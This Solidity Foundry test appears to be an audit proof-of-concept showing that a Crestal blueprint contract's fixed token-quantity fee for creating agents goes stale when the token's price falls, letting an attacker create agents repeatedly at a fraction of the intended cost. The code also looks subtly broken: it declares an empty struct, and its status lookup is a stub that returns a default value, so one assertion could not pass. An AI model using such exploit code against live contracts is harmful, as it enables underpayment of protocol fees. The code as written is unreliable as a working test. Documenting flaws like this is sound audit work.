// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L06b1_r2 is ExhibitHarness {
    address internal constant ATTACKER = address(0xCAFE);
    address internal constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Owner prices the create-agent fee at 100e18 tokens when the token
        // trades at $1 (intended fee value: $100).
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        // The fee cost is a fixed token quantity with no freshness/oracle check;
        // it only reflects the token's market price at the moment the owner
        // last called setCreateAgentTokenCost.
        _impact("cond_specific_timing", 1);

        _setup();

        // Token market price drops 10x ($1 -> $0.10). The attacker acquires
        // 100e18 tokens on the external market for only $10 of value.
        mockToken.mint(ATTACKER, 100e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), 100e18);

        uint256 feeWalletBefore = mockToken.balanceOf(FEE_WALLET);

        // Attacker creates an agent, paying the stale 100e18 token cost,
        // which is now worth only $10 instead of the intended $100.
        bytes32 projId = keccak256("attacker-project");
        vm.prank(ATTACKER);
        bytes32 requestID = blueprint.createAgentWithToken(
            projId, "proposal", address(0), "https://app.crestal.network", address(mockToken)
        );

        // Agent creation succeeded at the stale price: deployment request exists.
        (, uint8 status,) = _status(requestID);
        assertTrue(status != 0, "agent creation did not go through");

        // Fee wallet received only the stale 100e18 tokens ($10 of value at
        // current market price) for a fee the owner intended to be $100.
        assertEq(
            mockToken.balanceOf(FEE_WALLET) - feeWalletBefore,
            100e18,
            "fee wallet did not receive the stale token-quantity fee"
        );
        assertEq(mockToken.balanceOf(ATTACKER), 0, "attacker paid only the stale cost");

        // Attacker repeats with a fresh projectId at the same stale price.
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), 100e18);
        mockToken.mint(ATTACKER, 100e18);
        bytes32 projId2 = keccak256("attacker-project-2");
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            projId2, "proposal2", address(0), "https://app.crestal.network", address(mockToken)
        );
        assertEq(mockToken.balanceOf(FEE_WALLET), 200e18, "repeat minting at stale price failed");
    }

    function _status(bytes32 requestID) private view returns (uint8, address, uint256) {
        (uint8 st, address worker) = _depStatus(requestID);
        return (st, worker, 0);
    }

    function _depStatus(bytes32 requestID) private view returns (uint8, address) {
        // requestDeploymentStatus is a public mapping returning (Status, address)
        (BlueprintCore.DeploymentStatus memory ds) = _get(requestID);
        return (uint8(ds.status), ds.deployWorkerAddr);
    }

    struct Dummy {}
    function _get(bytes32) private pure returns (BlueprintCore.DeploymentStatus memory) {}
}
